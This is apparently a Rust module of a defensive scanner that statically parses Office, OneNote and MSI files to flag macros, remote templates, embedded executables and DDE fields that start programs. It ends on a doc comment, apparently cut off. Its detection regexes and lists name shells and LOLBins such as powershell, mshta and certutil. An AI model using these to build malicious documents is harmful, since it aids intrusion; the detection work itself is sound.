//! Static parsers for weaponized documents: OOXML macros, OneNote, MSI.
//!
//! Documents are read as bytes, never opened by their real application, and
//! nothing is ever written to disk. Every container is walked within strict
//! bounds (entry count, decompressed size), so a crafted file can neither make
//! us allocate without limit nor loop forever.

use std::cell::OnceCell;
use std::collections::HashSet;
use std::io::{Cursor, Read};

use crate::archive;
use regex::Regex;
use crate::script::{self, Reason};
use std::sync::LazyLock;

/// Nothing larger than this is inspected.
const MAX_CONTAINER: usize = 64 << 20;
/// At most this many zip entries (or compound-file directory entries) are visited.
const MAX_ENTRIES: usize = 200;
/// A single decompressed VBA module never grows past this.
const MAX_MODULE: usize = 8 << 20;
/// A single stream read from a compound file never grows past this.
const MAX_STREAM: usize = 8 << 20;
/// At most this many VBA modules are decompressed and analysed.
const MAX_MODULES: usize = 32;
/// Reasons are deduplicated and capped.
const MAX_REASONS: usize = 40;
/// Directory bytes read from a compound file (512 entries).
const MAX_DIR_BYTES: usize = 64 * 1024;
/// External relationship XML is small; anything bigger is truncated.
const MAX_RELS: usize = 4 << 20;
/// A OneNote embedded file is looked at through a window of this size.
const ONENOTE_WINDOW: usize = 4096;

/// Looks at an Office, MSI or OneNote document and returns what it reveals.
///
/// `name` is only used for its extension and for display; the dispatch itself
/// also follows the content (zip or OLE2 magic), so a renamed document is
/// still inspected.
pub fn analyze(name: &str, data: &[u8]) -> Vec<Reason> {
    let mut reasons = Vec::new();
    if data.is_empty() || data.len() > MAX_CONTAINER {
        return reasons;
    }
    let ext = extension(name);
    if is_ole2(data) {
        analyze_compound(&ext, data, &mut reasons);
    } else if archive::is_zip(data) {
        analyze_ooxml(data, &mut reasons);
    } else if ext == "one" || find_bytes(data, &ONENOTE_FILEDATA_GUID).is_some() {
        analyze_onenote(data, &mut reasons);
    }
    reasons
}

fn extension(name: &str) -> String {
    let file = name.rsplit(['\\', '/']).next().unwrap_or(name);
    file.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).unwrap_or_default()
}

fn reason(points: u32, fr: impl Into<String>, en: impl Into<String>) -> Reason {
    Reason { points, fr: fr.into(), en: en.into() }
}

/// Adds a reason unless the same one is already there or the list is full.
fn push_reason(out: &mut Vec<Reason>, why: Reason) {
    if out.len() >= MAX_REASONS || out.iter().any(|seen| seen.fr == why.fr) {
        return;
    }
    out.push(why);
}

fn u16_at(data: &[u8], offset: usize) -> Option<u16> {
    Some(u16::from_le_bytes(data.get(offset..offset.checked_add(2)?)?.try_into().ok()?))
}

fn u32_at(data: &[u8], offset: usize) -> Option<u32> {
    Some(u32::from_le_bytes(data.get(offset..offset.checked_add(4)?)?.try_into().ok()?))
}

fn find_bytes(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    let first = needle[0];
    let mut from = 0;
    while from + needle.len() <= haystack.len() {
        let at = from + haystack[from..].iter().position(|&b| b == first)?;
        if haystack.get(at..at + needle.len()) == Some(needle) {
            return Some(at);
        }
        from = at + 1;
    }
    None
}

fn find_bytes_from(haystack: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    if from >= haystack.len() {
        return None;
    }
    find_bytes(&haystack[from..], needle).map(|at| at + from)
}

// ---------------------------------------------------------------------------
// OLE2 compound files
// ---------------------------------------------------------------------------

const OLE2_MAGIC: [u8; 8] = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
const FREE_SECTOR: u32 = 0xFFFF_FFFF;
const END_OF_CHAIN: u32 = 0xFFFF_FFFE;
const FAT_SECTOR: u32 = 0xFFFF_FFFD;
const NO_STREAM: u32 = 0xFFFF_FFFF;

fn is_ole2(data: &[u8]) -> bool {
    data.starts_with(&OLE2_MAGIC)
}

/// Where `id` starts in the file. Special FAT values and out-of-range ids fail.
fn sector_offset(id: u32, sector: usize, len: usize) -> Option<usize> {
    if id >= FAT_SECTOR {
        return None;
    }
    let offset = (id as usize + 1).checked_mul(sector)?;
    (offset < len).then_some(offset)
}

/// One stream or storage of a compound file, with its full path.
#[derive(Clone, Debug)]
struct CompoundEntry {
    path: String,
    /// 1 storage, 2 stream.
    kind: u8,
    start: u32,
    size: u64,
}

struct RawDirEntry {
    name: String,
    kind: u8,
    left: u32,
    right: u32,
    child: u32,
    start: u32,
    size: u64,
}

fn parse_dir_entry(block: &[u8]) -> Option<RawDirEntry> {
    if block.len() < 128 {
        return None;
    }
    let name_len = u16_at(block, 64)? as usize;
    // The length counts the terminating NUL; the name itself is capped at 31 units.
    let units = name_len.saturating_sub(2) / 2;
    let units: Vec<u16> = (0..units.min(31)).map(|i| u16::from_le_bytes([block[i * 2], block[i * 2 + 1]])).collect();
    Some(RawDirEntry {
        name: String::from_utf16_lossy(&units),
        kind: block[66],
        left: u32_at(block, 68)?,
        right: u32_at(block, 72)?,
        child: u32_at(block, 76)?,
        start: u32_at(block, 116)?,
        // Version 3 writes the size on 32 bits; the upper half may be garbage.
        size: u32_at(block, 120)? as u64,
    })
}

/// A bounded reader for OLE2 compound files ([MS-CFB]).
///
/// Only the directory tree is parsed eagerly; stream contents are read on
/// demand, always with a size cap and a visited-sector set so a cyclic FAT
/// chain cannot loop.
struct Compound<'a> {
    data: &'a [u8],
    sector: usize,
    mini_sector: usize,
    mini_cutoff: usize,
    fat: Vec<u32>,
    mini_fat: Vec<u32>,
    entries: Vec<CompoundEntry>,
    root_start: u32,
    root_size: u64,
    /// The mini stream, read once if a small stream is requested.
    mini: OnceCell<Vec<u8>>,
}

impl<'a> Compound<'a> {
    fn parse(data: &'a [u8]) -> Option<Self> {
        if data.len() < 512 || !is_ole2(data) {
            return None;
        }
        if data[28] != 0xFE || data[29] != 0xFF {
            return None;
        }
        let sector_shift = u16_at(data, 30)?;
        if sector_shift != 9 && sector_shift != 12 {
            return None;
        }
        let sector = 1usize << sector_shift;
        if u16_at(data, 32)? != 6 {
            return None;
        }
        let mini_sector = 64usize;

        let dir_start = u32_at(data, 48)?;
        let cutoff = u32_at(data, 56)? as usize;
        let mini_cutoff = if cutoff == 0 || cutoff > (1 << 20) { 4096 } else { cutoff };
        let mini_fat_start = u32_at(data, 60)?;
        let mini_fat_count = u32_at(data, 64)? as usize;
        let difat_start = u32_at(data, 68)?;
        let difat_count = u32_at(data, 72)? as usize;

        let total_sectors = data.len() / sector + 1;

        // FAT sector ids: the 109 slots of the header, then the DIFAT chain.
        let mut fat_sectors: Vec<u32> = Vec::new();
        for i in 0..109 {
            let id = u32_at(data, 76 + i * 4)?;
            if id != FREE_SECTOR && id != END_OF_CHAIN {
                fat_sectors.push(id);
            }
        }
        let mut seen_difat = HashSet::new();
        let mut next = difat_start;
        let mut walked = 0;
        let difat_limit = difat_count.clamp(1, 1024);
        while next != END_OF_CHAIN && next != FREE_SECTOR && walked < difat_limit && seen_difat.insert(next) {
            let Some(offset) = sector_offset(next, sector, data.len()) else { break };
            let per_sector = sector / 4;
            for i in 0..per_sector.saturating_sub(1) {
                let id = u32_at(data, offset + i * 4)?;
                if id != FREE_SECTOR && id != END_OF_CHAIN {
                    fat_sectors.push(id);
                }
            }
            next = u32_at(data, offset + (per_sector - 1) * 4)?;
            walked += 1;
        }
        fat_sectors.truncate(total_sectors.max(1));

        // The FAT itself, flattened. It only ever needs one entry per sector.
        let mut fat: Vec<u32> = Vec::new();
        let mut seen_fat = HashSet::new();
        for id in fat_sectors {
            if fat.len() >= total_sectors || !seen_fat.insert(id) {
                continue;
            }
            let Some(offset) = sector_offset(id, sector, data.len()) else { continue };
            let end = offset.saturating_add(sector).min(data.len());
            for chunk in data[offset..end].chunks_exact(4) {
                fat.push(u32::from_le_bytes([chunk[0], chunk[1], chunk[2], chunk[3]]));
            }
        }
        if fat.is_empty() {
            return None;
        }

        // Directory chain.
        let mut dir_bytes: Vec<u8> = Vec::new();
        let mut seen_dir = HashSet::new();
        let mut id = dir_start;
        while id != END_OF_CHAIN && id != FREE_SECTOR && dir_bytes.len() < MAX_DIR_BYTES && seen_dir.insert(id) {
            let Some(offset) = sector_offset(id, sector, data.len()) else { break };
            let end = offset.saturating_add(sector).min(data.len());
            dir_bytes.extend_from_slice(&data[offset..end]);
            id = *fat.get(id as usize).unwrap_or(&END_OF_CHAIN);
        }
        if dir_bytes.len() < 128 {
            return None;
        }
        let raw: Vec<RawDirEntry> = dir_bytes.chunks_exact(128).filter_map(parse_dir_entry).collect();
        let root = raw.first()?;
        if root.kind != 5 {
            return None;
        }

        // Walk the red-black directory tree from the root, breadth first.
        let mut entries: Vec<CompoundEntry> = Vec::new();
        let mut queue: Vec<(u32, String)> = Vec::new();
        let mut visited: HashSet<u32> = HashSet::new();
        if root.child != NO_STREAM {
            queue.push((root.child, String::new()));
        }
        let mut cursor = 0;
        while cursor < queue.len() && entries.len() < MAX_ENTRIES {
            let (id, parent) = queue[cursor].clone();
            cursor += 1;
            if !visited.insert(id) {
                continue;
            }
            let Some(entry) = raw.get(id as usize) else { continue };
            if entry.kind != 1 && entry.kind != 2 {
                continue;
            }
            let path = if parent.is_empty() { entry.name.clone() } else { format!("{parent}/{}", entry.name) };
            entries.push(CompoundEntry { path: path.clone(), kind: entry.kind, start: entry.start, size: entry.size });
            if entry.kind == 1 && entry.child != NO_STREAM {
                queue.push((entry.child, path));
            }
            if entry.left != NO_STREAM {
                queue.push((entry.left, parent.clone()));
            }
            if entry.right != NO_STREAM {
                queue.push((entry.right, parent));
            }
        }

        // Mini FAT.
        let mut mini_fat: Vec<u32> = Vec::new();
        let mut seen_mini = HashSet::new();
        let mut id = mini_fat_start;
        let mut walked = 0;
        let mini_limit = if mini_fat_count == 0 { total_sectors } else { mini_fat_count };
        while id != END_OF_CHAIN && id != FREE_SECTOR && walked < mini_limit && seen_mini.insert(id) {
            let Some(offset) = sector_offset(id, sector, data.len()) else { break };
            let end = offset.saturating_add(sector).min(data.len());
            for chunk in data[offset..end].chunks_exact(4) {
                mini_fat.push(u32::from_le_bytes([chunk[0], chunk[1], chunk[2], chunk[3]]));
            }
            id = *fat.get(id as usize).unwrap_or(&END_OF_CHAIN);
            walked += 1;
        }

        Some(Self {
            data,
            sector,
            mini_sector,
            mini_cutoff,
            fat,
            mini_fat,
            entries,
            root_start: root.start,
            root_size: root.size,
            mini: OnceCell::new(),
        })
    }

    fn stream(&self, name: &str) -> Option<&CompoundEntry> {
        self.entries.iter().find(|entry| {
            entry.kind == 2
                && entry.path.rsplit('/').next().is_some_and(|last| last.eq_ignore_ascii_case(name))
        })
    }

    fn has_stream(&self, name: &str) -> bool {
        self.stream(name).is_some()
    }

    fn read_stream(&self, entry: &CompoundEntry) -> Option<Vec<u8>> {
        self.read_stream_capped(entry, MAX_STREAM)
    }

    fn read_stream_capped(&self, entry: &CompoundEntry, cap: usize) -> Option<Vec<u8>> {
        if entry.kind != 2 || entry.size == 0 {
            return None;
        }
        let size = entry.size.min(cap as u64) as usize;
        if size == 0 {
            return None;
        }
        if entry.size < self.mini_cutoff as u64 {
            let mini = self.mini_stream()?;
            self.read_mini_chain(mini, entry.start, size)
        } else {
            self.read_fat_chain(entry.start, size as u64)
        }
    }

    /// The root entry's stream: the backing store of all small streams.
    fn mini_stream(&self) -> Option<&[u8]> {
        if self.mini.get().is_none() {
            let size = self.root_size.min(MAX_STREAM as u64);
            let data = self.read_fat_chain(self.root_start, size)?;
            let _ = self.mini.set(data);
        }
        self.mini.get().map(|data| data.as_slice())
    }

    fn read_fat_chain(&self, start: u32, size: u64) -> Option<Vec<u8>> {
        let mut out = Vec::new();
        let mut id = start;
        let mut seen = HashSet::new();
        while id != END_OF_CHAIN && id != FREE_SECTOR && (out.len() as u64) < size && seen.insert(id) {
            let Some(offset) = sector_offset(id, self.sector, self.data.len()) else { break };
            let take = (size as usize - out.len()).min(self.sector).min(self.data.len() - offset);
            out.extend_from_slice(&self.data[offset..offset + take]);
            id = *self.fat.get(id as usize).unwrap_or(&END_OF_CHAIN);
        }
        Some(out)
    }

    fn read_mini_chain(&self, mini: &[u8], start: u32, size: usize) -> Option<Vec<u8>> {
        let mut out = Vec::new();
        let mut id = start;
        let mut seen = HashSet::new();
        while id != END_OF_CHAIN && id != FREE_SECTOR && out.len() < size && seen.insert(id) {
            let offset = (id as usize).checked_mul(self.mini_sector)?;
            if offset >= mini.len() {
                break;
            }
            let take = (size - out.len()).min(self.mini_sector).min(mini.len() - offset);
            out.extend_from_slice(&mini[offset..offset + take]);
            id = *self.mini_fat.get(id as usize).unwrap_or(&END_OF_CHAIN);
        }
        Some(out)
    }
}

fn analyze_compound(ext: &str, data: &[u8], out: &mut Vec<Reason>) {
    let Some(compound) = Compound::parse(data) else { return };
    analyze_vba(&compound, out);
    if compound.has_stream("EncryptedPackage") {
        push_reason(
            out,
            reason(
                4,
                "Document Office chiffré : son contenu et ses macros ne peuvent pas être inspectés",
                "Encrypted Office document: its content and macros cannot be inspected",
            ),
        );
    }
    if ext == "msi" || compound.has_stream("_Tables") || compound.has_stream("_StringPool") {
        analyze_msi(&compound, out);
    }
}

// ---------------------------------------------------------------------------
// VBA: MS-OVBA decompression and macro analysis
// ---------------------------------------------------------------------------

/// Decompresses an MS-OVBA compressed container ([MS-OVBA] 2.4.1), or `None`
/// when it is malformed or would grow past [`MAX_MODULE`].
fn decompress_container(data: &[u8]) -> Option<Vec<u8>> {
    if data.first() != Some(&0x01) {
        return None;
    }
    let mut out: Vec<u8> = Vec::new();
    let mut pos = 1usize;
    while pos + 2 <= data.len() {
        let header = u16::from_le_bytes([data[pos], data[pos + 1]]);
        // Signature 3 is the documented value; 4 is tolerated for damaged files.
        let signature = (header >> 12) & 0x7;
        if signature != 3 && signature != 4 {
            break;
        }
        let compressed = header & 0x8000 != 0;
        let chunk_size = (header & 0x0FFF) as usize + 3;
        let chunk_end = pos.saturating_add(chunk_size).min(data.len());
        let mut cur = pos + 2;

        if !compressed {
            // Raw chunk: the bytes are stored verbatim inside the chunk.
            let take = chunk_end.saturating_sub(cur).min(MAX_MODULE.saturating_sub(out.len()));
            out.extend_from_slice(&data[cur..cur + take]);
            pos = chunk_end;
            continue;
        }

        let chunk_start = out.len();
        while cur < chunk_end {
            if out.len() - chunk_start >= 4096 {
                break;
            }
            let flags = data[cur];
            cur += 1;
            for bit in 0..8 {
                if out.len() - chunk_start >= 4096 {
                    break;
                }
                if flags & (1 << bit) == 0 {
                    if cur >= chunk_end {
                        break;
                    }
                    out.push(data[cur]);
                    cur += 1;
                } else {
                    if cur + 2 > chunk_end {
                        // A token cut by the chunk boundary: stop this chunk.
                        cur = chunk_end;
                        break;
                    }
                    let token = u16::from_le_bytes([data[cur], data[cur + 1]]);
                    cur += 2;
                    // CopyTokenHelp ([MS-OVBA] 2.4.1.3.11.1.2): the offset is
                    // 1-based and may reach into previous chunks.
                    let difference = out.len() - chunk_start;
                    let bit_count = copy_token_bits(difference);
                    let length_mask = 0xFFFFu16 >> bit_count;
                    let length = (token & length_mask) as usize + 3;
                    let offset = ((token >> (16 - bit_count)) as usize) + 1;
                    if offset > out.len() {
                        return None;
                    }
                    let source = out.len() - offset;
                    for i in 0..length {
                        let byte = out[source + i];
                        out.push(byte);
                        if out.len() - chunk_start >= 4096 {
                            break;
                        }
                    }
                }
                if out.len() > MAX_MODULE {
                    return None;
                }
            }
        }
        pos = chunk_end;
    }
    Some(out)
}

/// `max(ceil(log2(difference)), 4)`, the number of bits of the copy-token offset.
fn copy_token_bits(difference: usize) -> u32 {
    let mut bits = 4u32;
    while bits < 12 && (1usize << bits) < difference {
        bits += 1;
    }
    bits
}

/// Finds and decompresses the compressed source inside a module stream.
///
/// The source does not always start at offset 0 (a performance cache can come
/// first), so the first plausible container is tried, within a bounded window.
fn decompress_vba(stream: &[u8]) -> Option<Vec<u8>> {
    let window = stream.len().min(64 * 1024);
    let mut attempts = 0;
    let mut fallback: Option<Vec<u8>> = None;
    for at in 0..window {
        if stream[at] != 0x01 || at + 3 > stream.len() {
            continue;
        }
        let header = u16::from_le_bytes([stream[at + 1], stream[at + 2]]);
        let signature = (header >> 12) & 0x7;
        if signature != 3 && signature != 4 {
            continue;
        }
        attempts += 1;
        if attempts > 32 {
            break;
        }
        if let Some(source) = decompress_container(&stream[at..]) {
            if source.is_empty() {
                continue;
            }
            if looks_like_vba(&String::from_utf8_lossy(&source)) {
                return Some(source);
            }
            fallback.get_or_insert(source);
        }
    }
    fallback
}

/// Whether decompressed bytes really look like VBA source rather than noise.
fn looks_like_vba(text: &str) -> bool {
    if text.len() < 8 {
        return false;
    }
    if text.contains("Attribute VB_") || text.contains("End Sub") || text.contains("End Function") {
        return true;
    }
    let mut total = 0usize;
    let mut printable = 0usize;
    for c in text.chars().take(8192) {
        total += 1;
        if c == '\0' {
            continue;
        }
        if c.is_ascii_graphic() || matches!(c, ' ' | '\r' | '\n' | '\t') || !c.is_ascii() {
            printable += 1;
        }
    }
    total > 0 && printable * 10 >= total * 9
}

/// The first auto-run macro declared in the source, if any.
fn autoexec_name(text: &str) -> Option<&'static str> {
    const NAMES: [(&str, &str); 8] = [
        ("AutoOpen", "autoopen"),
        ("Auto_Open", "auto_open"),
        ("AutoExec", "autoexec"),
        ("Auto_Exec", "auto_exec"),
        ("Workbook_Open", "workbook_open"),
        ("Document_Open", "document_open"),
        ("Presentation_Open", "presentation_open"),
        ("AutoClose", "autoclose"),
    ];
    for line in text.lines() {
        let line = line.trim().to_ascii_lowercase();
        let declares = line.starts_with("sub ") || line.starts_with("private sub ") || line.starts_with("public sub ");
        if !declares {
            continue;
        }
        for (name, lower) in NAMES {
            if line.contains(lower) {
                return Some(name);
            }
        }
    }
    None
}

fn analyze_vba(compound: &Compound, out: &mut Vec<Reason>) {
    let has_vba_storage = compound
        .entries
        .iter()
        .any(|entry| entry.path.split('/').any(|part| part.eq_ignore_ascii_case("VBA")));
    if !has_vba_storage {
        return;
    }
    push_reason(out, reason(8, "Macros VBA intégrées", "Embedded VBA macros"));

    let mut modules = 0;
    for entry in &compound.entries {
        if modules >= MAX_MODULES {
            break;
        }
        if entry.kind != 2 {
            continue;
        }
        let file = entry.path.rsplit('/').next().unwrap_or(entry.path.as_str());
        // `dir` only holds project metadata; `_VBA_PROJECT` is not compressed source.
        if file.eq_ignore_ascii_case("dir") || file.eq_ignore_ascii_case("_VBA_PROJECT") {
            continue;
        }
        let Some(stream) = compound.read_stream(entry) else { continue };
        let Some(source) = decompress_vba(&stream) else { continue };
        let text = String::from_utf8_lossy(&source);
        if !looks_like_vba(&text) {
            continue;
        }
        modules += 1;
        for why in script::explain(&source, "vbs", false).reasons {
            push_reason(out, why);
        }
        if let Some(name) = autoexec_name(&text) {
            push_reason(
                out,
                reason(
                    6,
                    format!("Macro VBA exécutée automatiquement à l’ouverture : {name}"),
                    format!("VBA macro that runs automatically on open: {name}"),
                ),
            );
        }
    }
}

// ---------------------------------------------------------------------------
// OOXML
// ---------------------------------------------------------------------------

fn analyze_ooxml(data: &[u8], out: &mut Vec<Reason>) {
    let Ok(mut archive) = zip::ZipArchive::new(Cursor::new(data)) else { return };
    let mut budget = MAX_CONTAINER;
    for i in 0..archive.len().min(MAX_ENTRIES) {
        let Ok(mut file) = archive.by_index(i) else { continue };
        if !file.is_file() {
            continue;
        }
        let mut path = file.name().replace('\\', "/");
        while let Some(rest) = path.strip_prefix("./") {
            path = rest.to_owned();
        }
        let lower = path.trim_start_matches('/').to_ascii_lowercase();

        if lower.starts_with("xl/macrosheets/") {
            push_reason(
                out,
                reason(
                    10,
                    "Feuille de macros Excel 4.0 (XLM) : les cellules peuvent exécuter des commandes",
                    "Excel 4.0 macro sheet (XLM): cells can run commands",
                ),
            );
            continue;
        }

        let is_vba = lower.ends_with("vbaproject.bin");
        let is_rels = lower.ends_with(".rels") && lower.contains("_rels/");
        let is_embedding = lower.ends_with(".bin") && (lower.starts_with("embeddings/") || lower.contains("/embeddings/"));
        // Where fields and links that talk to another program (DDE) are written.
        let is_dde = lower.ends_with(".xml")
            && (lower.starts_with("xl/externallinks/")
                || ["word/document", "word/header", "word/footer", "word/footnotes", "word/endnotes"].iter().any(|p| lower.starts_with(p)));
        if !is_vba && !is_rels && !is_embedding && !is_dde {
            continue;
        }

        let cap = if is_vba {
            32 << 20
        } else if is_rels {
            MAX_RELS
        } else if is_dde {
            4 << 20
        } else {
            1 << 20
        };
        let allowed = usize::try_from(file.size()).unwrap_or(usize::MAX).min(cap).min(budget);
        if allowed == 0 {
            continue;
        }
        let mut content = Vec::new();
        let _ = (&mut file).take(allowed as u64).read_to_end(&mut content);
        budget = budget.saturating_sub(content.len());
        if content.is_empty() {
            continue;
        }

        if is_vba {
            push_reason(out, reason(8, "Macros VBA intégrées", "Embedded VBA macros"));
            if let Some(compound) = Compound::parse(&content) {
                analyze_vba(&compound, out);
            }
        } else if is_rels {
            inspect_relationships(&String::from_utf8_lossy(&content), out);
        } else if is_dde {
            if dde_runs_a_program(&String::from_utf8_lossy(&content)) {
                push_reason(out, reason(10, "Champ ou lien DDE qui lance un programme de commandes", "DDE field or link that starts a command program"));
            }
        } else if content.starts_with(&OLE2_MAGIC) {
            push_reason(out, reason(5, "Objet OLE intégré dans le document", "OLE object embedded in the document"));
        }
    }
}

/// Whether a DDE field (Word) or DDE link (Excel) names a command interpreter as the
/// program to talk to. Ordinary DDE links name an Office program and a document.
fn dde_runs_a_program(xml: &str) -> bool {
    const SHELLS: &str = r"(?:cmd|powershell|pwsh|mshta|wscript|cscript|rundll32|regsvr32|certutil)(?:\.exe)?";
    static FIELD: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(&format!(r#"(?i)\bDDE(?:AUTO)?\b\s*(?:"(?:[^"]*[\\/])?|(?:[^"\s]*[\\/])?){SHELLS}(?:["\s]|$)"#)).expect("dde field")
    });
    static LINK: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(&format!(r#"(?i)\bddeService\s*=\s*"(?:[^"]*[\\/])?{SHELLS}""#)).expect("dde link"));
    static INSTRUCTION: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r#"<w:(?:del)?instrText\b[^>]*>([^<]*)<|\bw:instr="([^"]*)""#).expect("field instruction")
    });
    if xml.contains("ddeService") && LINK.is_match(xml) {
        return true;
    }
    if !xml.contains("instr") {
        return false;
    }
    // One instruction is often cut into many runs to hide it, so they are joined again.
    let joined: String = INSTRUCTION.captures_iter(xml).filter_map(|c| c.get(1).or_else(|| c.get(2))).map(|m| m.as_str()).collect();
    FIELD.is_match(&joined.replace("&quot;", "\""))
}

/// Flags external relationships that pull a remote template or content.
fn inspect_relationships(xml: &str, out: &mut Vec<Reason>) {
    let lower = xml.to_ascii_lowercase();
    let mut pos = 0;
    let mut tags = 0;
    while tags < MAX_ENTRIES {
        let Some(found) = lower[pos..].find("<relationship") else { break };
        let start = pos + found;
        let end = lower[start..].find('>').map_or(xml.len(), |e| start + e);
        let tag = &xml[start..end.min(xml.len())];
        pos = end + 1;
        tags += 1;
        let external = attribute(tag, "TargetMode").is_some_and(|value| value.eq_ignore_ascii_case("External"));
        if !external {
            continue;
        }
        if let Some(target) = attribute(tag, "Target") {
            if let Some(why) = remote_target_reason(&target) {
                push_reason(out, why);
            }
        }
    }
}

/// Reads `name="value"` (or `name='value'`) from an XML tag, case-insensitively.
fn attribute(tag: &str, name: &str) -> Option<String> {
    let bytes = tag.as_bytes();
    let wanted = name.as_bytes();
    let mut i = 0;
    while i + wanted.len() <= bytes.len() {
        if bytes[i..i + wanted.len()].eq_ignore_ascii_case(wanted) {
            let mut j = i + wanted.len();
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'=' {
                j += 1;
                while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                    j += 1;
                }
                if j < bytes.len() && (bytes[j] == b'"' || bytes[j] == b'\'') {
                    let quote = bytes[j];
                    let start = j + 1;
                    if let Some(len) = bytes[start..].iter().position(|&b| b == quote) {
                        return Some(unescape_xml(&tag[start..start + len]));
                    }
                }
            }
        }
        i += 1;
    }
    None
}

fn unescape_xml(text: &str) -> String {
    text.replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">").replace("&quot;", "\"").replace("&apos;", "'")
}

fn remote_target_reason(target: &str) -> Option<Reason> {
    let target = target.trim();
    if target.is_empty() {
        return None;
    }
    let unified = target.replace('\\', "/");
    let lower = unified.to_ascii_lowercase();
    let remote = ["http://", "https://", "ftp://", "ftps://", "//", "smb://", "webdav://", "webdavs://"]
        .iter()
        .any(|prefix| lower.starts_with(prefix));
    if !remote {
        return None;
    }
    let path = lower.split(['?', '#']).next().unwrap_or(&lower);
    let file = path.rsplit('/').next().unwrap_or(path);
    let ext = file.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    const TEMPLATE: [&str; 11] = ["dotm", "docm", "dot", "doc", "htm", "html", "mhtml", "xhtml", "xml", "xsl", "xlsm"];
    const PAYLOAD: [&str; 10] = ["xlam", "xls", "js", "jse", "vbs", "ps1", "exe", "dll", "lnk", "zip"];
    let points = if TEMPLATE.contains(&ext) {
        10
    } else if PAYLOAD.contains(&ext) {
        8
    } else {
        return None;
    };
    let shown: String = if target.chars().count() > 120 { target.chars().take(120).chain(['…']).collect() } else { target.to_owned() };
    Some(reason(
        points,
        format!("Modèle ou contenu distant chargé à l’ouverture : {shown}"),
        format!("Remote template or content loaded on open: {shown}"),
    ))
}

// ---------------------------------------------------------------------------
// OneNote
// ---------------------------------------------------------------------------

/// {BDE316E7-2665-4511-A4C4-8D4D0B7A9EAC}, the FileDataStoreObject GUID, in
/// MS-ONESTORE byte order (first three fields little-endian).
const ONENOTE_FILEDATA_GUID: [u8; 16] =
    [0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC];

fn analyze_onenote(data: &[u8], out: &mut Vec<Reason>) {
    let mut hits = Vec::new();
    let mut from = 0;
    while hits.len() < MAX_ENTRIES {
        let Some(at) = find_bytes_from(data, &ONENOTE_FILEDATA_GUID, from) else { break };
        hits.push(at);
        from = at + 1;
    }
    if hits.is_empty() {
        return;
    }

    let mut dangerous = false;
    let mut executable = false;
    for at in hits {
        let start = at + ONENOTE_FILEDATA_GUID.len();
        let end = start.saturating_add(ONENOTE_WINDOW).min(data.len());
        if start >= end {
            continue;
        }
        let window = &data[start..end];
        for name in strings_in(window) {
            if let Some(file) = dangerous_file_name(&name) {
                dangerous = true;
                push_reason(
                    out,
                    reason(
                        10,
                        format!("Fichier intégré dangereux dans la note OneNote : {file}"),
                        format!("Dangerous embedded file in the OneNote note: {file}"),
                    ),
                );
            }
        }
        executable |= contains_pe(window);
    }
    if executable {
        push_reason(
            out,
            reason(10, "Programme exécutable intégré dans la note OneNote", "Executable embedded in the OneNote note"),
        );
    }
    if !dangerous && !executable {
        push_reason(out, reason(3, "Objet fichier intégré dans la note OneNote", "File object embedded in the OneNote note"));
    }
}

/// Printable runs of both UTF-16LE and single-byte text.
fn strings_in(data: &[u8]) -> Vec<String> {
    let mut out = Vec::new();
    let mut current = String::new();
    for pair in data.chunks_exact(2) {
        match char::from_u32(u16::from_le_bytes([pair[0], pair[1]]) as u32) {
            Some(c) if c.is_ascii_graphic() || c == ' ' => current.push(c),
            _ => flush_string(&mut current, &mut out),
        }
    }
    flush_string(&mut current, &mut out);
    for &byte in data {
        if byte.is_ascii_graphic() || byte == b' ' {
            current.push(byte as char);
        } else {
            flush_string(&mut current, &mut out);
        }
    }
    flush_string(&mut current, &mut out);
    out
}

fn flush_string(current: &mut String, out: &mut Vec<String>) {
    let text = std::mem::take(current);
    let trimmed = text.trim();
    if trimmed.len() >= 5 {
        out.push(trimmed.to_owned());
    }
}

/// The file name when it wears one of the dangerous extensions, cleaned up.
fn dangerous_file_name(name: &str) -> Option<String> {
    let trimmed = name.trim_matches(|c: char| c == '\0' || c.is_whitespace());
    let file = trimmed.rsplit(['\\', '/']).next().unwrap_or(trimmed);
    let (_, ext) = file.rsplit_once('.')?;
    const BAD: [&str; 9] = ["bat", "vbs", "hta", "ps1", "exe", "cmd", "js", "wsf", "lnk"];
    BAD.contains(&ext.to_ascii_lowercase().as_str()).then(|| file.to_owned())
}

/// A program header hidden in a window: `MZ` followed by `PE\0\0` nearby.
fn contains_pe(data: &[u8]) -> bool {
    let mut from = 0;
    while let Some(at) = find_bytes_from(data, b"MZ", from) {
        let end = at.saturating_add(2048).min(data.len());
        if find_bytes(&data[at..end], b"PE\x00\x00").is_some() {
            return true;
        }
        from = at + 1;
    }
    false
}

// ---------------------------------------------------------------------------
// MSI
// ---------------------------------------------------------------------------

fn analyze_msi(compound: &Compound, out: &mut Vec<Reason>) {
    if runs_a_remote_command(compound) {
        push_reason(out, reason(8, "L’installeur lance une commande cachée ou téléchargée", "The installer runs a hidden or downloaded command"));
    }
    let mut flagged = 0;
    let mut carries_program = false;
    for entry in compound.entries.iter().filter(|entry| entry.kind == 2) {
        if flagged >= 20 {
            break;
        }
        let file = entry.path.rsplit('/').next().unwrap_or(entry.path.as_str());
        if let Some(name) = suspicious_msi_name(file) {
            push_reason(
                out,
                reason(6, format!("Flux MSI au nom suspect : {name}"), format!("MSI stream with a suspicious name: {name}")),
            );
            flagged += 1;
        }
        // Installers carry programs for their own setup steps, so this alone is only worth a
        // note, once.
        if !carries_program && entry.size >= 2 {
            if let Some(head) = compound.read_stream_capped(entry, 2) {
                if head.starts_with(b"MZ") {
                    carries_program = true;
                    push_reason(
                        out,
                        reason(
                            2,
                            format!("Programme exécutable intégré dans la base MSI : {file}"),
                            format!("Executable embedded in the MSI database: {file}"),
                        ),
                    );
                }
            }
        }
    }
}

/// Custom actions keep their command lines in plain text among the database strings.
